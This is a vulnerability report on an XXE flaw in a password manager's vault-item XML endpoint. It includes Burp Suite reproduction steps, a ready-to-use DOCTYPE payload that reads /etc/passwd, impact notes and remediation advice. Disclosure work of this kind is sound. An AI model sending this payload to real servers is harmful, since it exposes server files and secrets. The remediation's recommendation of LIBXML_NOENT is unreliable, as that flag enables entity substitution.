## Title
XML External Entity (XXE) via Vault Item Registration — SecureVault Password Manager

## Description
**Affected URL:** https://register.pwnedbox.site/index.php

The SecureVault Password Manager application accepts vault item data as
XML (Content-Type: application/xml) when a user saves a new item via
the "Add Vault Item" form. The XML parser processes external entity
declarations without restriction, allowing an attacker to inject a
malicious DOCTYPE and reference local files using the file:// protocol.

The injected entity value is reflected back in every field of the JSON
response, making this a Classic (in-band) XXE vulnerability. All XML
fields in the vault item structure — site, url, username, password,
and category — are vulnerable to entity expansion.

## Steps to Reproduce
1. Log in to SecureVault at https://register.pwnedbox.site/ and click
   "+ Add Item".
2. Fill in any values and click Save. Intercept the outgoing POST
   request to /index.php in Burp Suite.
   Normal request body:
   <?xml version="1.0" encoding="UTF-8"?>
   <vault_item>
     <site>asdf</site>
     <url>https://asdf.com</url>
     <username>asdf</username>
     <password>asdf</password>
     <category>Websites</category>
   </vault_item>
3. Send the intercepted request to Repeater.
4. Replace the body with the following XXE payload:
   <?xml version="1.0" encoding="UTF-8"?>
   <!DOCTYPE foo [ <!ENTITY payload SYSTEM "file:///etc/passwd"> ]>
   <vault_item>
     <site>&payload;</site>
     <url>&payload;</url>
     <username>&payload;</username>
     <password>&payload;</password>
     <category>&payload;</category>
   </vault_item>
5. Send the request. The full contents of /etc/passwd are reflected in
   all five fields of the JSON response.

## POC (Proof of Concept)
<img width="1917" height="1027" alt="1" src="https://github.com/user-attachments/assets/68bc7fb2-b578-4353-abb1-cc687b47e3b4" />
<img width="1920" height="1033" alt="2" src="https://github.com/user-attachments/assets/9fccede4-23fd-4467-b2be-935534ba0af4" />
<img width="1920" height="1023" alt="3" src="https://github.com/user-attachments/assets/bd70ae71-90d5-4180-ba8e-184e48603e91" />


## Impact
An attacker with a valid session can read arbitrary local files from
the server by injecting external entity references into the XML vault
item body. The full /etc/passwd was retrieved and reflected in all
five response fields simultaneously. This could be used to read
application config files, .env files, or other sensitive server-side
files.

## Remediation
1. Disable external entity processing in the XML parser —
   use LIBXML_NOENT | LIBXML_NONET flags, or call
   libxml_disable_entity_loader(true) in PHP < 8.0.
2. Disable DOCTYPE declarations entirely if not required.
3. Switch the vault item API to accept JSON instead of XML —
   eliminates the XXE attack surface completely.
